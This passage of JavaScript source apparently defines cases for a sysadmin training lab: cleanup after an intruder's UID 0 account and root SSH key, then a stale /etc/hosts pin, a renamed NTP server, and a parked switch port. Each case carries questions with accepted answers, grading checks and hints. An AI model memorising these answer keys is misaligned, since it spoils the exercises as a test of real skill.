        if (w.length === 2) return c.m.cmds.gpasswd(c, ['-d', w[0], w[1]]).out ? R(`Removing user \`${w[0]}' from group \`${w[1]}' ...\nDone.\n`) : c.m.cmds.gpasswd(c, ['-d', w[0], w[1]]);
        return c.m.cmds.userdel(c, a);
      },
      pkill: (c, a, stdin) => {
        const ui = a.indexOf('-u'); if (ui < 0) return CMDS.pkill(c, a, stdin);
        const user = a[ui + 1]; if (c.user !== 'root' && user !== c.user) return R('', 'pkill: killing pid 4533 failed: Operation not permitted', 1);
        const hits = c.m.procs.filter(p => p.user === user); hits.forEach(p => c.m.killPid(p.pid)); return R('', '', hits.length ? 0 : 1);
      },
    };
    m.cmds.userdel.help = 'delete an account: userdel [-f] [-r] USER'; m.cmds.gpasswd.help = 'remove from a group: gpasswd -d USER GROUP';
  },
  questions: [
    { text: 'Which existing account did the attacker log in with first?', answers: ['jdev'] },
    { text: 'From which IP address?', answers: ['198.51.100.61'] },
  ],
  objectives: [
    { text: 'No account except root has UID 0', check: m => Object.entries(m.users).every(([u, v]) => u === 'root' || v.uid !== 0) && !/^(?!root:)[^:]+:x:0:/m.test(m.read('/etc/passwd') || '') },
    { text: 'The attacker’s live session is closed', check: m => !m.procs.some(p => p.user === 'sysupdate') },
    { text: 'Only the admin’s own key can log in as root', check: m => { const k = m.read('/root/.ssh/authorized_keys') || ''; return k.includes('admin@ops-laptop') && !k.includes('backup@db-02'); } },
    { text: 'jdev has no sudo and is locked until the password is reset', check: m => m.users.jdev && !m.users.jdev.groups.includes('sudo') && m.users.jdev.locked },
  ],
  hints: [
    'List every UID 0 account: <code>awk -F: \'$3 == 0\' /etc/passwd</code>. Then read the story in order: <code>sudo grep -E "sshd|sudo|useradd|usermod" /var/log/auth.log</code>.',
    'They are still here: <code>who</code> and <code>ps aux | grep sysupdate</code>. End it with <code>sudo pkill -KILL -u sysupdate</code> before deleting the account.',
    '<code>sudo userdel sysupdate</code> refuses because UID 0 is shared with root. <code>sudo userdel -f sysupdate</code> is correct here. Then check <code>sudo cat /root/.ssh/authorized_keys</code>: whose keys are those?',
    'Remove the unknown key with <code>sudo nano /root/.ssh/authorized_keys</code>. Close the original door: <code>sudo gpasswd -d jdev sudo</code> and <code>sudo passwd -l jdev</code>.',
  ],
  learned: [
    '<b>UID, not name, is what matters.</b> Any account with UID 0 is root. Audits should compare UIDs, not look for the name “root”.',
    '<b>Attackers build several doors.</b> A new root account and a root SSH key: removing one leaves the other. Check sessions, accounts, keys and cron.',
    '<b>Temporary access must expire.</b> jdev was given sudo “for now” and a guessable password did the rest. Time-limited grants, and fail2ban or keys-only SSH, would have stopped this.',
    '<b>Treat the data as gone.</b> <code>pg_dumpall</code> ran. That makes this a data breach: escalate, rotate database credentials, and follow your notification process.',
  ],
},
);

// ═══════════════════════════════════════ NETWORK
function pingArgs(a) { const o = { size: 56, df: false, count: 4, dest: null }; for (let i = 0; i < a.length; i++) { const x = a[i]; if (x === '-s') o.size = +a[++i]; else if (x === '-c') o.count = Math.min(+a[++i] || 4, 6); else if (x === '-M') o.df = a[++i] === 'do'; else if (/^-[WiIw]$/.test(x)) i++; else if (!x.startsWith('-')) o.dest = x; } return o; }
const pingOut = (dest, ip, size, n, ms, ttl) => `PING ${dest} (${ip}) ${size}(${size + 28}) bytes of data.\n${Array.from({ length: n }, (_, i) => `${size + 8} bytes from ${ip}: icmp_seq=${i + 1} ttl=${ttl} time=${(ms + (i % 3) * ms * 0.06).toFixed(1)} ms`).join('\n')}\n\n--- ${dest} ping statistics ---\n${n} packets transmitted, ${n} received, 0% packet loss\n`;
const pingLost = (dest, ip, size, n, extra = '') => R(`PING ${dest} (${ip}) ${size}(${size + 28}) bytes of data.\n${extra}\n--- ${dest} ping statistics ---\n${n} packets transmitted, 0 received, ${extra ? `+${n} errors, ` : ''}100% packet loss\n`, '', 1);
const SW_PORTS = 24;
function switchState() {
  const ports = {};
  for (let n = 1; n <= SW_PORTS; n++) ports[n] = { desc: `Desk 2F-${two(n)}`, mode: 'access', vlan: 20, voice: 30, shut: false, portfast: true, dev: n % 4 !== 3 };
  Object.assign(ports[14], { desc: 'PARKED - unused', vlan: 99, voice: null, shut: true, portfast: false, dev: true });
  Object.assign(ports[22], { desc: 'Printer PRN-2F-01', voice: null });
  Object.assign(ports[23], { desc: 'AP-2F-EAST', vlan: 10, voice: null });
  Object.assign(ports[24], { desc: 'Uplink to CORE-01', mode: 'trunk', vlan: 1, voice: null, portfast: false });
  return { ports, vlans: { 1: 'default', 10: 'MGMT', 20: 'STAFF', 30: 'VOICE', 99: 'PARKING' }, mode: 'exec', iface: null, saved: null };
}
const swClone = s => JSON.parse(JSON.stringify(s.ports));
CASES3.push(
{
  id: 'net-hosts', track: 'net', no: 'NET-0341', sev: 'P2', level: 'Beginner', minutes: 15,
  title: 'Only one server can’t reach payments', host: 'app-01', from: 'Checkout team',
  summary: 'Checkout on app-01 fails to reach the payments API; every other server is fine.',
  ticket: ['Since 07:00 every checkout on <b>app-01</b> fails with <code>connect EHOSTUNREACH</code> to <code>payments.internal</code>. app-02 and app-03 run the same code and work fine.', 'The platform team moved the payments service to a new server this morning and updated DNS. Find out why app-01 didn’t follow, and fix it.'],
  setup(m) {
    m.hostname = 'app-01'; m.write('/etc/hostname', 'app-01\n');
    m.write('/etc/hosts', `127.0.0.1 localhost\n${m.ip} app-01\n\n# Payments API: pinned during the June migration, remove after cut-over (JM)\n10.0.5.80   payments.internal\n`);
    m.write('/etc/nsswitch.conf', '# /etc/nsswitch.conf\npasswd:         files systemd\ngroup:          files systemd\nhosts:          files dns\nnetworks:       files\n');
    m.net.hosts['payments.internal'] = '10.0.5.85'; m.net.lan['10.0.5.85'] = 'payments-02';
    m.write('/var/log/platform-changes.txt', 'Nov 30 06:55  payments.internal moved from payments-01 (10.0.5.80) to payments-02 (10.0.5.85). DNS updated, TTL 300. payments-01 powered off.\n');
    m.flags.checkoutIp = '10.0.5.80';
    m.service('checkout', { desc: 'Checkout service', user: 'admin', cmd: 'java -jar /opt/checkout/checkout.jar', procName: 'java', listen: [{ proto: 'tcp', addr: '0.0.0.0', port: 8080 }], onStart: mm => { mm.flags.checkoutIp = mm.resolve('payments.internal').ip; mm.log('checkout', `INFO  PaymentsClient: resolved payments.internal -> ${mm.flags.checkoutIp} (cached for the life of the process)`); } });
    for (const t of ['07:02:11', '07:02:40', '07:15:03']) m.log('checkout', `ERROR PaymentsClient: POST https://payments.internal/v1/charges failed: connect EHOSTUNREACH 10.0.5.80:443 (${t})`);
    m.onTick = mm => { if (mm.services.checkout.active === 'active' && mm.flags.checkoutIp !== '10.0.5.85' && mm.minute % 3 === 0) mm.log('checkout', 'ERROR PaymentsClient: connect EHOSTUNREACH 10.0.5.80:443'); };
    m.cmds = {
      curl: (c, a, stdin) => {
        const url = a.filter(x => !x.startsWith('-')).pop() || '';
        if (!/payments\.internal|10\.0\.5\.8[05]/.test(url)) return CMDS.curl(c, a, stdin);
        const host = /^(?:https?:\/\/)?([^/:]+)/.exec(url)[1], ip = c.m.resolve(host).ip;
        if (ip === '10.0.5.80') return R('', `curl: (7) Failed to connect to ${host} port 443 after 3071 ms: No route to host`, 7);
        return R(a.some(x => /^-[a-zA-Z]*I/.test(x)) ? 'HTTP/1.1 200 OK\ncontent-type: application/json\n' : '{"status":"ok","service":"payments","node":"payments-02"}\n');
      },
    };
  },
  questions: [
    { text: 'What address does DNS give for payments.internal?', answers: ['10.0.5.85'] },
    { text: 'Which file made app-01 ignore DNS?', answers: ['/etc/hosts', 'hosts', 'etc/hosts'] },
  ],
  objectives: [
    { text: 'app-01 resolves payments.internal the same way DNS does', check: m => m.resolve('payments.internal').ip === '10.0.5.85' },
    { text: 'localhost and app-01 are still in /etc/hosts', check: m => /^127\.0\.0\.1\s+localhost/m.test(m.read('/etc/hosts') || '') && /\sapp-01\b/.test(m.read('/etc/hosts') || '') },
    { text: 'The checkout service is using the new payments server', check: m => m.services.checkout.active === 'active' && m.flags.checkoutIp === '10.0.5.85' },
  ],
  hints: [
    'Compare what DNS says with what this machine actually uses: <code>dig payments.internal +short</code> versus <code>getent hosts payments.internal</code>.',
    'They differ. <code>getent</code> follows <code>/etc/nsswitch.conf</code>: <code>hosts: files dns</code>. Files come first. <code>cat /etc/hosts</code>.',
    'Remove only the payments line: <code>sudo nano /etc/hosts</code>. Check with <code>getent hosts payments.internal</code> and <code>curl https://payments.internal/health</code>.',
    'The service still fails? Read <code>journalctl -u checkout</code>: it cached the old address when it started. <code>sudo systemctl restart checkout</code>.',
  ],
  learned: [
    '<b>dig asks DNS; your apps ask the system resolver.</b> <code>getent hosts</code> shows what programs really get, /etc/hosts included.',
    '<b>/etc/hosts wins.</b> With <code>hosts: files dns</code>, a pinned entry overrides DNS forever, even after the server it pointed to is gone.',
    '<b>Temporary pins need an expiry.</b> “Remove after cut-over” was written in June. Config management or a ticket would have caught it.',
    '<b>Many apps cache DNS.</b> Java and others resolve once at start-up. After fixing name resolution, restart the client.',
  ],
},
{
  id: 'net-ntp', track: 'net', no: 'NET-0344', sev: 'P2', level: 'Beginner', minutes: 15,
  title: 'Logged out the moment they log in', host: 'api-02', from: 'Support · many customer reports',
  summary: 'Fresh logins are rejected as “expired” by one API server.',
  ticket: ['Customers are bounced back to the login page right after signing in, about half the time. The API logs on <b>api-02</b> say <code>jwt expired</code> for tokens issued seconds earlier. api-01 is fine.', 'The load balancer sends half the traffic to each server. Find out what is different on api-02 and fix it properly.'],
  setup(m) {
    m.hostname = 'api-02'; m.write('/etc/hostname', 'api-02\n');
    m.net.hosts['time.corp.internal'] = '10.0.5.2'; m.net.lan['10.0.5.2'] = 'ns1';
    m.clock = { offset: 541, synced: false, server: null, logged: false };
    m.write('/etc/systemd/timesyncd.conf', '#  This file is part of systemd.\n# See timesyncd.conf(5) for details.\n\n[Time]\nNTP=ntp.corp.internal\n#FallbackNTP=0.debian.pool.ntp.org 1.debian.pool.ntp.org 2.debian.pool.ntp.org 3.debian.pool.ntp.org\n#RootDistanceMaxSec=5\n#PollIntervalMinSec=32\n#PollIntervalMaxSec=2048\n');
    m.write('/srv/netdocs/services.txt', 'Internal services\n  DNS ............ 10.0.5.1\n  Time (NTP) ..... time.corp.internal (10.0.5.2)   (renamed from ntp.corp.internal on Nov 12, CHG-7781)\n  Mail relay ..... smtp.corp.internal\n\nOutbound NTP (123/udp) to the internet is blocked by the firewall.\n');
    const ts = m.service('systemd-timesyncd', { desc: 'Network Time Synchronization', active: 'inactive', enabled: false, cmd: '/lib/systemd/systemd-timesyncd', user: 'systemd-timesync', listen: [],
      onStart: mm => { const t = (mm.read('/etc/systemd/timesyncd.conf') || '').split('\n').filter(l => !l.trim().startsWith('#')).join('\n'); mm.clock.servers = (/^\s*NTP\s*=\s*(.*)$/m.exec(t)?.[1] || '').split(/\s+/).filter(Boolean); if (!mm.clock.servers.length) mm.clock.servers = ['0.debian.pool.ntp.org']; mm.clock.logged = false; } });
    ts.logs.push('Nov 12 09:15:40 api-02 systemd-timesyncd[412]: Contacted time server 10.0.5.2:123 (ntp.corp.internal).', 'Nov 12 14:02:11 api-02 systemd[1]: Stopping systemd-timesyncd.service - Network Time Synchronization...', 'Nov 12 14:02:11 api-02 systemd[1]: Stopped systemd-timesyncd.service - Network Time Synchronization.');
    m.service('api', { desc: 'Customer API', user: 'admin', cmd: 'node /srv/api/server.js', procName: 'node', listen: [{ proto: 'tcp', addr: '0.0.0.0', port: 3000 }] });
    const t0 = 3 * 3600 + 14 * 60 + 7;
    const clock = mm => { const s = Math.round(t0 + mm.minute * 23 + mm.clock.offset); return `${two(Math.floor(s / 3600))}:${two(Math.floor(s / 60) % 60)}:${two(s % 60)}`; };
    m.clockStr = clock;
    for (const u of ['kchen', 'dkim', 'asmith']) m.log('api', `WARN auth: rejected token for ${u}: TokenExpiredError: jwt expired at 2026-11-30T03:19:0${u.length}Z (server time 03:23:0${u.length})`);
    m.onTick = mm => {
      const s = mm.services['systemd-timesyncd'];
      if (s.active === 'active' && !mm.clock.synced) {
        const hit = mm.clock.servers.find(n => mm.resolve(n).ip === '10.0.5.2');
        if (hit) { mm.clock.offset = 0; mm.clock.synced = true; mm.clock.server = hit; mm.log('systemd-timesyncd', `Contacted time server 10.0.5.2:123 (${hit}).`); mm.log('systemd-timesyncd', `Initial clock synchronization to Mon 2026-11-30 ${clock(mm)} UTC.`); }
        else if (!mm.clock.logged) { mm.clock.logged = true; for (const n of mm.clock.servers) { const r = mm.resolve(n); mm.log('systemd-timesyncd', r.ip ? `Timed out waiting for reply from ${r.ip}:123 (${n}).` : `Failed to resolve ${n}: Name or service not known`); } }
      }
      if (s.active !== 'active') mm.clock.synced = false;
      if (!mm.clock.synced && mm.minute % 4 === 0) mm.log('api', 'WARN auth: rejected token: TokenExpiredError: jwt expired');
    };
    m.cmds = {
      date: (c, a) => {
        if (a[0] === '-s' || a[0] === '--set') { if (c.user !== 'root') return R('', 'date: cannot set date: Operation not permitted', 1); c.m.clock.offset = 2; c.m.flags.manual = true; return R(`Mon Nov 30 ${clock(c.m)} UTC 2026\n`); }
        return R(`Mon Nov 30 ${clock(c.m)} UTC 2026\n`);
      },
      timedatectl: (c, a) => {
        const s = c.m.services['systemd-timesyncd'], v = a[0] || 'status';
        if (v === 'status') return R(`               Local time: Mon 2026-11-30 ${clock(c.m)} UTC\n           Universal time: Mon 2026-11-30 ${clock(c.m)} UTC\n                 RTC time: Mon 2026-11-30 ${clock(c.m)}\n                Time zone: Etc/UTC (UTC, +0000)\nSystem clock synchronized: ${c.m.clock.synced ? 'yes' : 'no'}\n              NTP service: ${s.active === 'active' ? 'active' : 'inactive'}\n          RTC in local TZ: no\n`);
        if (v === 'set-ntp') {
          if (c.user !== 'root') return R('', 'Failed to set ntp: Access denied (try sudo)', 1);
          if (/^(true|yes|1|on)$/.test(a[1] || '')) { s.enabled = true; c.m.startService('systemd-timesyncd'); } else { s.enabled = false; c.m.stopService('systemd-timesyncd'); }
          return R();
        }
        if (v === 'timesync-status') {
          if (s.active !== 'active') return R('', 'Failed to query server: Could not activate remote peer: unit is inactive.', 1);
          const sv = c.m.clock.server || c.m.clock.servers?.[0];
          return R(`       Server: ${c.m.clock.synced ? '10.0.5.2' : 'n/a'} (${sv})\nPoll interval: ${c.m.clock.synced ? '34min 8s' : '0'} (min: 32s; max 34min 8s)\n${c.m.clock.synced ? '       Offset: +312us\n        Delay: 488us\n Packet count: 1\n' : ' Packet count: 0\n'}`);
        }
        if (v === 'show-timesync') return R(`SystemNTPServers=${(c.m.clock.servers || ['ntp.corp.internal']).join(' ')}\nFallbackNTPServers=0.debian.pool.ntp.org 1.debian.pool.ntp.org 2.debian.pool.ntp.org 3.debian.pool.ntp.org\nServerName=${c.m.clock.server || ''}\n`);
        return R('', `timedatectl: this lab supports status, set-ntp true|false, timesync-status, show-timesync`, 1);
      },
      ntpdate: () => R('', 'bash: ntpdate: command not found (this server uses systemd-timesyncd: see timedatectl)', 127),
      chronyc: () => R('', 'bash: chronyc: command not found (this server uses systemd-timesyncd: see timedatectl)', 127),
    };
    m.cmds.timedatectl.help = 'clock and NTP status: timedatectl, timedatectl timesync-status, sudo timedatectl set-ntp true';
  },
  questions: [
    { text: 'About how many minutes ahead was api-02’s clock?', answers: ['9', 'nine', '9 minutes'] },
    { text: 'Which NTP server name in timesyncd.conf no longer exists?', answers: ['ntp.corp.internal'] },
  ],
  objectives: [
    { text: 'The clock is synchronised by NTP again', check: m => m.clock.synced },
    { text: 'timesyncd uses the internal time server and starts at boot', check: m => /^\s*NTP\s*=.*\b(time\.corp\.internal|10\.0\.5\.2)\b/m.test(m.read('/etc/systemd/timesyncd.conf') || '') && m.services['systemd-timesyncd'].enabled },
    { text: 'Fresh logins are accepted again', check: m => m.clock.synced && Math.abs(m.clock.offset) < 1 },
  ],
  hints: [
    'Tokens “expired” seconds after they were issued means the two servers disagree on the time. Run <code>date</code>, then <code>timedatectl</code>.',
    '“NTP service: inactive”. Look at its history: <code>journalctl -u systemd-timesyncd</code>, and its settings: <code>cat /etc/systemd/timesyncd.conf</code>.',
    'Does that server still exist? <code>dig ntp.corp.internal</code>, and read <code>/srv/netdocs/services.txt</code>. Set <code>NTP=time.corp.internal</code> with <code>sudo nano /etc/systemd/timesyncd.conf</code>.',
    '<code>sudo timedatectl set-ntp true</code> enables and starts timesyncd (or <code>sudo systemctl restart systemd-timesyncd</code> if it is already on). Then <code>timedatectl timesync-status</code>.',
  ],
  learned: [
    '<b>Time is a dependency.</b> Tokens, TLS certificates, Kerberos and log correlation all assume clocks agree. A few minutes is enough to break logins.',
    '<b>Clocks drift.</b> Virtual machines without NTP can lose or gain seconds every hour. 18 days without sync added up to 9 minutes.',
    '<b>Renames break silently.</b> The NTP server was renamed and nobody checked who still used the old name.',
    '<b>Monitor the offset</b>, not just whether the service runs: alert when <code>System clock synchronized</code> is “no” for more than an hour.',
  ],
},
{
  id: 'net-vlan', track: 'net', no: 'NET-0349', sev: 'P3', level: 'Intermediate', minutes: 20,
  console: 'serial console · SW-2F-01',
  title: 'The new desk has no network', host: 'SW-2F-01', from: 'Facilities · new starter, desk 2F-14',
  summary: 'A PC on desk 2F-14 only gets a 169.254 address. You are on the floor switch’s console.',
  ticket: ['New starter at desk <b>2F-14</b>: the PC shows “Unidentified network” and a 169.254.x.x address. The cable is fine; a laptop at the next desk works on the same cable.', 'The desk’s wall socket is patched to port <b>Gi1/0/14</b> on SW-2F-01. You are logged in to the switch console. Make the port work like the other desk ports, and make sure the fix survives a reboot.'],
  setup(m) {
    m.hostname = 'SW-2F-01';
    const sw = m.sw = switchState(); m.flags.before = swClone(sw);
    m.prompt = () => `SW-2F-01${sw.mode === 'config' ? '(config)' : sw.mode === 'if' ? '(config-if)' : ''}#`;
    const P = n => `Gi1/0/${n}`;
    const portOf = words => { const t = words.join('').replace(/^interface/i, ''); const x = /^(?:g|gi|gig|giga|gigabit|gigabitethernet)?(?:ethernet)?1\/0\/(\d+)$/i.exec(t); return x && +x[1] >= 1 && +x[1] <= SW_PORTS ? +x[1] : null; };
    const up = p => !p.shut && p.dev;
    const vlanPorts = v => Object.entries(sw.ports).filter(([, p]) => p.mode === 'access' && p.vlan === v).map(([n]) => P(n));
    const ifCfg = n => { const p = sw.ports[n]; return `interface GigabitEthernet1/0/${n}\n${p.desc ? ` description ${p.desc}\n` : ''}${p.mode === 'trunk' ? ' switchport mode trunk\n' : `${p.vlan !== 1 ? ` switchport access vlan ${p.vlan}\n` : ''} switchport mode access\n`}${p.voice ? ` switchport voice vlan ${p.voice}\n` : ''}${p.portfast && p.mode === 'access' ? ' spanning-tree portfast\n' : ''}${p.shut ? ' shutdown\n' : ''}!\n`; };
    const runCfg = () => `Building configuration...\n\nCurrent configuration : 4211 bytes\n!\nversion 15.2\nhostname SW-2F-01\n!\n${Object.entries(sw.vlans).filter(([v]) => v !== '1').map(([v, n]) => `vlan ${v}\n name ${n}\n!\n`).join('')}${Object.keys(sw.ports).map(ifCfg).join('')}interface Vlan10\n ip address 10.0.10.21 255.255.255.0\n!\nip default-gateway 10.0.10.1\nend\n`;
    const dhcp = () => { const p = sw.ports[14]; return up(p) && p.vlan === 20 && p.mode === 'access'; };
    const show = w => {
      const k = (w[0] || '').toLowerCase(), k2 = (w[1] || '').toLowerCase();
      if (/^vl/.test(k)) return `\nVLAN Name                             Status    Ports\n---- -------------------------------- --------- -------------------------------\n${Object.entries(sw.vlans).map(([v, n]) => { const ps = vlanPorts(+v); const chunks = []; for (let i = 0; i < ps.length; i += 4) chunks.push(ps.slice(i, i + 4).join(', ')); return `${v.padEnd(4)} ${n.padEnd(32)} active    ${chunks[0] || ''}${chunks.slice(1).map(x => '\n' + ' '.repeat(48) + x).join('')}`; }).join('\n')}\n`;
      if (/^int/.test(k) && /^st/.test(k2)) return `\nPort      Name               Status       Vlan       Duplex  Speed Type\n${Object.entries(sw.ports).map(([n, p]) => `${P(n).padEnd(9)} ${p.desc.slice(0, 18).padEnd(18)} ${(p.shut ? 'disabled' : p.dev ? 'connected' : 'notconnect').padEnd(12)} ${(p.mode === 'trunk' ? 'trunk' : String(p.vlan)).padEnd(10)} ${up(p) ? 'a-full' : '  auto'}  ${up(p) ? 'a-1000' : '  auto'} 10/100/1000BaseTX`).join('\n')}\n`;
      if (/^int/.test(k)) { const n = portOf(w.slice(1)); if (!n) return '% Invalid input detected at \'^\' marker.\n'; const p = sw.ports[n]; return `GigabitEthernet1/0/${n} is ${p.shut ? 'administratively down' : p.dev ? 'up' : 'down'}, line protocol is ${up(p) ? 'up (connected)' : 'down (' + (p.shut ? 'disabled' : 'notconnect') + ')'}\n  Description: ${p.desc}\n  MTU 1500 bytes, BW 1000000 Kbit/sec\n  Full-duplex, 1000Mb/s, media type is 10/100/1000BaseTX\n`; }
      if (/^run/.test(k)) { if (/^int/.test(k2)) { const n = portOf(w.slice(2)); return n ? `Building configuration...\n\nCurrent configuration : 160 bytes\n!\n${ifCfg(n)}end\n` : '% Invalid input detected at \'^\' marker.\n'; } return runCfg(); }
      if (/^star/.test(k)) return sw.saved ? sw.savedText : runCfgOf(m.flags.before);
      if (/^mac/.test(k)) { const n = portOf(w.slice(2)); const rows = Object.entries(sw.ports).filter(([pn, p]) => up(p) && (!n || +pn === n) && p.mode === 'access').map(([pn, p]) => ` ${String(p.vlan).padEnd(4)}  a4bb.6d3c.${(0x9100 + +pn).toString(16)}    DYNAMIC     ${P(pn)}`); return `          Mac Address Table\n-------------------------------------------\nVlan    Mac Address       Type        Ports\n----    -----------       --------    -----\n${rows.join('\n')}\nTotal Mac Addresses for this criterion: ${rows.length}\n`; }
      if (/^ip/.test(k)) return `MacAddress          IpAddress        Lease(sec)  Type           VLAN  Interface\n------------------  ---------------  ----------  -------------  ----  --------------------\n${[1, 2, 5, 9].map(n => `A4:BB:6D:3C:91:${two(n)}   10.0.20.${40 + n}       ${86000 + n * 11}       dhcp-snooping   20    GigabitEthernet1/0/${n}`).join('\n')}${dhcp() ? '\nA4:BB:6D:3C:91:0E   10.0.20.77       86400       dhcp-snooping   20    GigabitEthernet1/0/14' : ''}\nTotal number of bindings: ${dhcp() ? 5 : 4}\n`;
      if (/^log/.test(k)) return `Log Buffer (8192 bytes):\n*Nov  2 10:41:07: %SYS-5-CONFIG_I: Configured from console by netops (port audit: park unused ports)\n*Nov  2 10:41:07: %LINK-5-CHANGED: Interface GigabitEthernet1/0/14, changed state to administratively down\n${m.flags.logs || ''}`;
      if (/^ver/.test(k)) return 'Cisco IOS Software, C2960X Software, Version 15.2(7)E9, RELEASE SOFTWARE (fc1)\nSW-2F-01 uptime is 41 weeks, 2 days\n';
      return '% Supported here: show vlan brief | interfaces status | interfaces Gi1/0/N | running-config [interface Gi1/0/N] | startup-config | mac address-table [interface Gi1/0/N] | ip dhcp snooping binding | logging\n';
    };
    const runCfgOf = ports => { const save = sw.ports; sw.ports = ports; const t = runCfg().replace('Current configuration', 'Startup configuration'); sw.ports = save; return t; };
    const bad = '% Invalid input detected at \'^\' marker.\n';
    const run = (name, args, stdin, viaDo) => {
      const w = [name, ...args]; const k = name.toLowerCase();
      if (/^(include|inc|i|exclude|ex|begin|be)$/.test(k)) { const re = new RegExp(args.join(' '), 'i'); const ls = lines(stdin || ''); const out = /^e/.test(k) ? ls.filter(l => !re.test(l)) : /^b/.test(k) ? ls.slice(Math.max(0, ls.findIndex(l => re.test(l)))) : ls.filter(l => re.test(l)); return R(join(out)); }
      if (k === 'help' || k === '?') return R(sw.mode === 'exec' ? 'Exec commands:\n  show ...                 look (show vlan brief, show interfaces status, show running-config ...)\n  configure terminal       enter configuration mode (conf t)\n  write memory             save the running config so it survives a reboot (wr)\n  copy running-config startup-config\n\n  Lab:  objectives · hint · submit ANSWER\n' : sw.mode === 'config' ? 'Configure commands:\n  interface Gi1/0/N        configure one port (int g1/0/14)\n  do show ...              run a show command from here\n  end | exit\n' : 'Interface commands:\n  description TEXT\n  switchport mode access\n  switchport access vlan N\n  switchport voice vlan N\n  spanning-tree portfast\n  shutdown | no shutdown\n  do show ...\n  exit | end\n');
      if (k === 'do' && sw.mode !== 'exec') return /^(sh|sho|show|wr|write)$/i.test(args[0] || '') ? run(args[0], args.slice(1), stdin, true) : R('', bad, 1);
      if (/^(sh|sho|show)$/.test(k)) return sw.mode === 'exec' || viaDo ? R(show(args)) : R('', bad + '(lab: in configuration mode, prefix it with "do": do show vlan brief)', 1);
      if (/^en(a|ab|abl|able)?$/.test(k)) return R();
      if (k === 'end' || (k === 'exit' && sw.mode === 'config')) { if (sw.mode !== 'exec') m.flags.logs = (m.flags.logs || '') + `*Nov 30 03:${two(14 + m.minute % 45)}: %SYS-5-CONFIG_I: Configured from console by admin on vty0\n`; sw.mode = 'exec'; sw.iface = null; return R(); }
      if (k === 'exit' && sw.mode === 'if') { sw.mode = 'config'; sw.iface = null; return R(); }
      if (k === 'exit' || k === 'logout') return R('(this is a lab: the console session stays open)\n');
      if (sw.mode === 'exec' || viaDo) {
        if (/^conf/.test(k)) { sw.mode = 'config'; return R('Enter configuration commands, one per line.  End with CNTL/Z.\n'); }
        if (/^(wr|write)$/.test(k) || (/^copy$/.test(k) && /^run/.test(args[0] || '') && /^start/.test(args[1] || ''))) { sw.saved = swClone(sw); sw.savedText = runCfg().replace('Current configuration', 'Startup configuration'); return R(k === 'copy' ? 'Destination filename [startup-config]? \nBuilding configuration...\n[OK]\n' : 'Building configuration...\n[OK]\n'); }
        if (/^(reload)$/.test(k)) return R('', '% (lab) not now: this switch serves the whole floor', 1);
        if (k === 'ping') return R(`Type escape sequence to abort.\nSending 5, 100-byte ICMP Echos to ${args[0] || '?'}, timeout is 2 seconds:\n!!!!!\nSuccess rate is 100 percent (5/5)\n`);
        return R('', bad, 1);
      }
      if (/^int/.test(k)) { if (/^ra/.test(args[0] || '')) return R('', '% (lab) configure one port at a time here: interface Gi1/0/14', 1); const n = portOf(args); if (!n) return R('', bad, 1); sw.mode = 'if'; sw.iface = n; return R(); }
      if (sw.mode !== 'if') return R('', bad, 1);
      const p = sw.ports[sw.iface]; const no = k === 'no'; const v = no ? args : w; const c0 = (v[0] || '').toLowerCase();
      if (/^desc/.test(c0)) { p.desc = no ? '' : v.slice(1).join(' '); return R(); }
      if (/^shut/.test(c0)) { p.shut = !no; m.flags.logs = (m.flags.logs || '') + `*Nov 30 03:${two(14 + m.minute % 45)}: %LINK-${no ? '3-UPDOWN' : '5-CHANGED'}: Interface GigabitEthernet1/0/${sw.iface}, changed state to ${no ? (p.dev ? 'up' : 'down') : 'administratively down'}\n`; return R(); }
      if (/^span/.test(c0)) { p.portfast = !no; return R(no ? '' : '%Warning: portfast should only be enabled on ports connected to a single\n host. Connecting hubs, concentrators, switches, bridges, etc... to this\n interface  when portfast is enabled, can cause temporary bridging loops.\n Use with CAUTION\n'); }
      if (/^sw/.test(c0)) {
        const c1 = (v[1] || '').toLowerCase(), c2 = (v[2] || '').toLowerCase();
        if (/^mo/.test(c1)) { p.mode = /^t/.test(c2) ? 'trunk' : 'access'; return R(); }
        if (/^(ac|vo)/.test(c1) && /^vl/.test(c2)) {
          const key = /^ac/.test(c1) ? 'vlan' : 'voice';
          if (no) { p[key] = key === 'vlan' ? 1 : null; return R(); }
          const n = +v[3]; if (!(n >= 1 && n <= 4094)) return R('', bad, 1);
          let note = ''; if (!sw.vlans[n]) { sw.vlans[n] = 'VLAN' + String(n).padStart(4, '0'); note = '% Access VLAN does not exist. Creating vlan ' + n + '\n'; }
          p[key] = n; return R(note);
        }
      }
      return R('', bad, 1);
    };
    const target = {};
    for (const n of ['show', 'configure', 'interface', 'switchport', 'description', 'shutdown', 'no', 'write', 'copy', 'end', 'exit', 'do', 'include', 'help']) target[n] = null;
    m.cmds = new Proxy(target, { get: (t, k) => typeof k === 'string' ? (c, a, stdin) => run(k, a, stdin) : undefined });
    m.banner = 'User Access Verification\n\nSW-2F-01 · Cisco Catalyst 2960-X · console via the terminal server\nType help (or ?) for the commands this lab supports.';
  },
  questions: [
    { text: 'Which VLAN was port Gi1/0/14 in?', answers: ['99', 'vlan 99', 'vlan99', 'parking'] },
    { text: 'What IP address did the new PC get?', answers: ['10.0.20.77'], before: m => !(m.sw.ports[14].vlan === 20 && !m.sw.ports[14].shut) && 'The PC has no address yet.' },
  ],
  objectives: [
    { text: 'Gi1/0/14 is an access port in the staff VLAN (20)', check: m => m.sw.ports[14].mode === 'access' && m.sw.ports[14].vlan === 20 },
    { text: 'The port is enabled and the PC has an address', check: m => !m.sw.ports[14].shut },
    { text: 'The change is saved to the startup config', check: m => m.sw.saved && m.sw.saved[14].vlan === 20 && !m.sw.saved[14].shut },
    { text: 'No other port was changed', check: m => Object.entries(m.flags.before).every(([n, p]) => +n === 14 || JSON.stringify(p) === JSON.stringify(m.sw.ports[n])) },
  ],
  hints: [
    'Compare the broken port with one that works: <code>show interfaces status</code>, then <code>show running-config interface Gi1/0/14</code> and <code>show running-config interface Gi1/0/13</code>.',
    'Two differences matter: the VLAN (see <code>show vlan brief</code>) and the word <code>shutdown</code>. <code>show logging</code> tells you who parked it and when.',
    '<code>configure terminal</code>, <code>interface Gi1/0/14</code>, <code>description Desk 2F-14</code>, <code>switchport access vlan 20</code>, <code>switchport voice vlan 30</code>, <code>spanning-tree portfast</code>, <code>no shutdown</code>, <code>end</code>.',
    'Check it worked: <code>show ip dhcp snooping binding</code>. Then save it, or it is lost on the next reboot: <code>write memory</code>.',
  ],
  learned: [
    '<b>169.254.x.x means “no DHCP answer”.</b> The link may be up, but the port is in a VLAN with no DHCP server, or not passing traffic at all.',
